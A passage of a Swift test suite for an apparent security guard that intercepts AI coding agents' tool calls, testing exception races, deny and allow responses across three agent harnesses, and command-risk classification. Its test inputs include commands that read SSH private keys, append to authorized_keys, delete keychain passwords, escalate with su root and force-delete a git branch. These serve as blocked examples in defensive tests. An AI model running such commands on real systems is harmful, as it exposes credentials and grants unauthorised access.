          "muteAlertNotifications": false,
          "enforceWorkspaceBoundary": true,
          "notifyOnNewPublicEndpoint": true,
          "blockNewTools": false,
          "blockedNewToolsAgents": [],
          "rules": [],
          "approvedWorkspaces": [{"id":"00000000-0000-0000-0000-000000000001","path":"\(workspaceA.path)","label":"wsA","isEnabled":true,"createdAt":"2026-01-01T00:00:00Z"}],
          "trustedDestinations": [],
          "updatedAt": "2026-01-01T00:00:00Z"
        }
        """
        let configURL = SecureStorage.guardConfigURL(root: tempRoot)
        try SecureStorage.writeUserOnlyFile(Data(legacyV1JSON.utf8), to: configURL)
        let store = GuardPolicyStore(rootDirectory: tempRoot)
        let migrated = try XCTUnwrap(try store.migrateIfNeeded())
        XCTAssertEqual(migrated.schemaVersion, GuardPolicySnapshot.currentSchemaVersion)
        XCTAssertEqual(migrated.mode, .protect)
        XCTAssertEqual(migrated.approvedWorkspaces.count, 1)
        XCTAssertFalse(migrated.rules.isEmpty)
        let backupURL = configURL.deletingLastPathComponent().appendingPathComponent("policy.v2.bak.json")
        XCTAssertTrue(FileManager.default.fileExists(atPath: backupURL.path))
    }

    // MARK: - 8. Cross-process event-forwarder exception race, 3-harness enforcement & classification

    private func forwarderBinaryURL() throws -> URL {
        let productsDir = Bundle(for: Stage4PolicyAndAuthTests.self).bundleURL.deletingLastPathComponent()
        let url = productsDir.appendingPathComponent("event-forwarder")
        XCTAssertTrue(FileManager.default.isExecutableFile(atPath: url.path), "Missing event-forwarder at \(url.path)")
        return url
    }

    private func runForwarderProcess(
        binary: URL,
        agent: String,
        hookEvent: String,
        stdinData: Data,
        spoolDir: URL,
        guardRoot: URL,
        homeDir: URL
    ) -> (exitCode: Int32, stdout: String, stderr: String) {
        let proc = Process()
        proc.executableURL = binary
        proc.arguments = [
            "--agent", agent,
            "--event", hookEvent,
            "--spool-dir", spoolDir.path,
            "--guard-root", guardRoot.path
        ]
        var env = ProcessInfo.processInfo.environment
        env["HOME"] = homeDir.path
        proc.environment = env

        let inPipe = Pipe()
        let outPipe = Pipe()
        let errPipe = Pipe()
        proc.standardInput = inPipe
        proc.standardOutput = outPipe
        proc.standardError = errPipe

        do {
            try proc.run()
            inPipe.fileHandleForWriting.write(stdinData)
            inPipe.fileHandleForWriting.closeFile()
            proc.waitUntilExit()
        } catch {
            XCTFail("Process run failed: \(error)")
        }

        let out = String(data: outPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
        let err = String(data: errPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
        return (proc.terminationStatus, out, err)
    }

    func testRealForwarderCrossProcessAtomicOverlappingExceptionConsumption() async throws {
        let binary = try forwarderBinaryURL()
        let mgr = makeManager(auth: .authorized)
        var policy = mgr.currentPolicy()
        policy.mode = .protect
        policy.approvedWorkspaces = [WorkspaceException(path: workspaceA.path)]
        if let idx = policy.rules.firstIndex(where: { $0.id == "outside-workspace-write" }) {
            policy.rules[idx].action = .block
        }
        try mgr.policyStore.save(policy)

        let sshDirCanonical = ProtectedPaths.canonicalize(
            fakeHome.appendingPathComponent(".ssh").path,
            relativeTo: nil,
            homeDirectory: fakeHome
        )
        let customSecretRule = GuardRule(
            id: "test-temp-secrets",
            packID: "credentials",
            name: "Temp home secrets",
            description: "Temp secrets rule using absolute canonical path",
            category: .credentials,
            severity: .critical,
            action: .block,
            isEnabled: true,
            bypassesWorkspaceTrust: true,
            requiresUserPresenceForException: false,
            isCustom: true,
            operations: [.read, .write, .delete, .execute],
            pathPatterns: ["\(sshDirCanonical)/**"]
        )
        _ = try await mgr.upsertRule(customSecretRule)

        let lease = try AppLivenessLease.acquire(rootDirectory: tempRoot)
        defer { lease.release() }

        let sshTarget = ProtectedPaths.canonicalize(
            fakeHome.appendingPathComponent(".ssh/id_xproc").path,
            relativeTo: nil,
            homeDirectory: fakeHome
        )
        _ = try await mgr.grantException(
            agent: .claudeCode, sessionID: "sess-xproc", operation: .write,
            resourcePath: sshTarget, ruleID: "outside-workspace-write",
            oneTimeUse: true, expiresAt: Date().addingTimeInterval(300)
        )
        _ = try await mgr.grantException(
            agent: .claudeCode, sessionID: "sess-xproc", operation: .write,
            resourcePath: sshTarget, ruleID: "test-temp-secrets",
            oneTimeUse: true, expiresAt: Date().addingTimeInterval(300)
        )

        let spoolDir = tempRoot.appendingPathComponent("spool", isDirectory: true)
        try FileManager.default.createDirectory(at: spoolDir, withIntermediateDirectories: true)
        let payload = preToolWritePayload(sessionID: "sess-xproc", filePath: sshTarget)
        let homeURL = fakeHome!
        let guardURL = tempRoot!

        let lock = NSLock()
        var allowCount = 0
        var denyCount = 0
        DispatchQueue.concurrentPerform(iterations: 16) { _ in
            let proc = Process()
            proc.executableURL = binary
            proc.arguments = [
                "--agent", "claude",
                "--event", "PreToolUse",
                "--spool-dir", spoolDir.path,
                "--guard-root", guardURL.path
            ]
            var env = ProcessInfo.processInfo.environment
            env["HOME"] = homeURL.path
            proc.environment = env
            let inPipe = Pipe()
            let outPipe = Pipe()
            let errPipe = Pipe()
            proc.standardInput = inPipe
            proc.standardOutput = outPipe
            proc.standardError = errPipe
            try? proc.run()
            inPipe.fileHandleForWriting.write(payload)
            inPipe.fileHandleForWriting.closeFile()
            proc.waitUntilExit()
            let out = String(data: outPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
            let err = String(data: errPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
            lock.lock()
            if out.contains("\"permissionDecision\":\"deny\"") {
                denyCount += 1
            } else if proc.terminationStatus == 0 && out.trimmingCharacters(in: .whitespacesAndNewlines) == "{}" {
                allowCount += 1
            } else {
                XCTFail("Unexpected forwarder output: exit=\(proc.terminationStatus) out=\(out) err=\(err)")
            }
            lock.unlock()
        }

        XCTAssertEqual(allowCount, 1, "Across 16 OS processes, strictly 1 process must win overlapping one-time exception")
        XCTAssertEqual(denyCount, 15)
        XCTAssertTrue(mgr.exceptionStore.listActive().isEmpty)
    }

    func testPracticalAgentSecurityEnforcementAcrossAllThreeHarnesses() async throws {
        let binary = try forwarderBinaryURL()
        let mgr = makeManager(auth: .authorized)
        var policy = mgr.currentPolicy()
        policy.mode = .protect
        policy.approvedWorkspaces = [WorkspaceException(path: workspaceA.path)]
        try mgr.policyStore.save(policy)

        let lease = try AppLivenessLease.acquire(rootDirectory: tempRoot)
        defer { lease.release() }

        let spoolDir = tempRoot.appendingPathComponent("spool-harness", isDirectory: true)
        try FileManager.default.createDirectory(at: spoolDir, withIntermediateDirectories: true)
        let tildeSSHKey = "~/.ssh/id_ed25519"

        // 1. Claude PreToolUse block -> exit 0 + permissionDecision=deny
        let claudeDeny = runForwarderProcess(
            binary: binary, agent: "claude", hookEvent: "PreToolUse",
            stdinData: preToolBashPayload(sessionID: "s-cl", command: "cat \(tildeSSHKey)"),
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertEqual(claudeDeny.exitCode, 0)
        XCTAssertTrue(claudeDeny.stdout.contains("\"permissionDecision\":\"deny\""))

        // 2. Codex PreToolUse block -> exit 2 + decision=block + stderr reason
        let codexPayload = Data(#"{"session_id":"s-cx","tool_name":"Bash","tool_input":{"command":"cat \#(tildeSSHKey)"}}"#.utf8)
        let codexDeny = runForwarderProcess(
            binary: binary, agent: "codex", hookEvent: "PreToolUse",
            stdinData: codexPayload,
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertEqual(codexDeny.exitCode, 2)
        XCTAssertTrue(codexDeny.stdout.contains("\"decision\":\"block\""))
        XCTAssertFalse(codexDeny.stderr.isEmpty)

        // 3. Antigravity pre_tool_execution deny & allow contracts
        let agDenyPayload = Data(#"{"session_id":"s-ag","tool_name":"run_command","tool_input":{"command":"cat \#(tildeSSHKey)"}}"#.utf8)
        let agDeny = runForwarderProcess(
            binary: binary, agent: "antigravity", hookEvent: "pre_tool_execution",
            stdinData: agDenyPayload,
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertEqual(agDeny.exitCode, 0)
        XCTAssertTrue(agDeny.stdout.contains("\"decision\":\"deny\""))

        let agAllowPayload = Data(#"{"session_id":"s-ag","tool_name":"run_command","tool_input":{"command":"git status"}}"#.utf8)
        let agAllow = runForwarderProcess(
            binary: binary, agent: "antigravity", hookEvent: "pre_tool_execution",
            stdinData: agAllowPayload,
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertEqual(agAllow.exitCode, 0)
        XCTAssertEqual(agAllow.stdout.trimmingCharacters(in: .whitespacesAndNewlines), "{\"decision\":\"allow\"}")

        // 4. Read-only session via real binary: git status / sed -n allowed; sed --in-place / echo redirect denied
        _ = try await mgr.setSessionReadOnly("s-ro-bin", readOnly: true)
        let roGitStatus = runForwarderProcess(
            binary: binary, agent: "claude", hookEvent: "PreToolUse",
            stdinData: preToolBashPayload(sessionID: "s-ro-bin", command: "git status"),
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertEqual(roGitStatus.stdout.trimmingCharacters(in: .whitespacesAndNewlines), "{}")

        let roSedWrite = runForwarderProcess(
            binary: binary, agent: "claude", hookEvent: "PreToolUse",
            stdinData: preToolBashPayload(sessionID: "s-ro-bin", command: "sed --in-place 's/a/b/' \(workspaceA.path)/f.txt"),
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertTrue(roSedWrite.stdout.contains("session-read-only"))

        let roEchoRedirect = runForwarderProcess(
            binary: binary, agent: "claude", hookEvent: "PreToolUse",
            stdinData: preToolBashPayload(sessionID: "s-ro-bin", command: "echo hi > \(workspaceA.path)/f.txt"),
            spoolDir: spoolDir, guardRoot: tempRoot, homeDir: fakeHome
        )
        XCTAssertTrue(roEchoRedirect.stdout.contains("session-read-only"))
    }

    func testExecutionTimeClassificationWrappersRedirectsAndReadOnlyCommands() {
        let envWrapper = CommandRiskAnalyzer.analyze(
            rawCommand: "env FOO=bar bash -lc \"sed --in-place 's/a/b/' ~/.ssh/config\"",
            homeDirectory: fakeHome
        )
        XCTAssertEqual(envWrapper.inferredFileOperation, .write)
        XCTAssertTrue(envWrapper.referencedPaths.contains { $0.hasSuffix(".ssh/config") })

        let redirect = CommandRiskAnalyzer.analyze(
            rawCommand: "echo key > ~/.ssh/authorized_keys",
            homeDirectory: fakeHome
        )
        XCTAssertEqual(redirect.inferredFileOperation, .write)

        for readCmd in ["git -C /tmp status", "git diff", "ls -la", "sed -n '1,10p' README.md"] {
            let analysis = CommandRiskAnalyzer.analyze(rawCommand: readCmd, homeDirectory: fakeHome)
            XCTAssertEqual(analysis.inferredFileOperation, .read, "Expected .read for '\(readCmd)'")
        }

        for unsafe in ["tar -xf archive.tar", "scp a b", "rsync a b", "awk 'BEGIN {system(\"touch x\")}'", "security delete-generic-password -s test", "openssl genpkey -out key.pem", "sh -lc 'touch /tmp/file'"] {
            XCTAssertNotEqual(CommandRiskAnalyzer.analyze(rawCommand: unsafe, homeDirectory: fakeHome).inferredFileOperation, .read, unsafe)
        }
        XCTAssertTrue(CommandRiskAnalyzer.analyze(rawCommand: "su root", homeDirectory: fakeHome).riskIDs.contains("privilege-escalation"))
        XCTAssertTrue(ProtectedPaths.matchesPattern("**/*.pem", canonicalPath: "/tmp/project/key.pem", homeDirectory: fakeHome))
        XCTAssertTrue(ProtectedPaths.matchesPattern("**/.git/config", canonicalPath: "/tmp/a/b/.git/config", homeDirectory: fakeHome))
        let destructiveGit = CommandRiskAnalyzer.analyze(rawCommand: "git branch -D main", homeDirectory: fakeHome)
        XCTAssertEqual(destructiveGit.inferredFileOperation, .execute)
    }
}
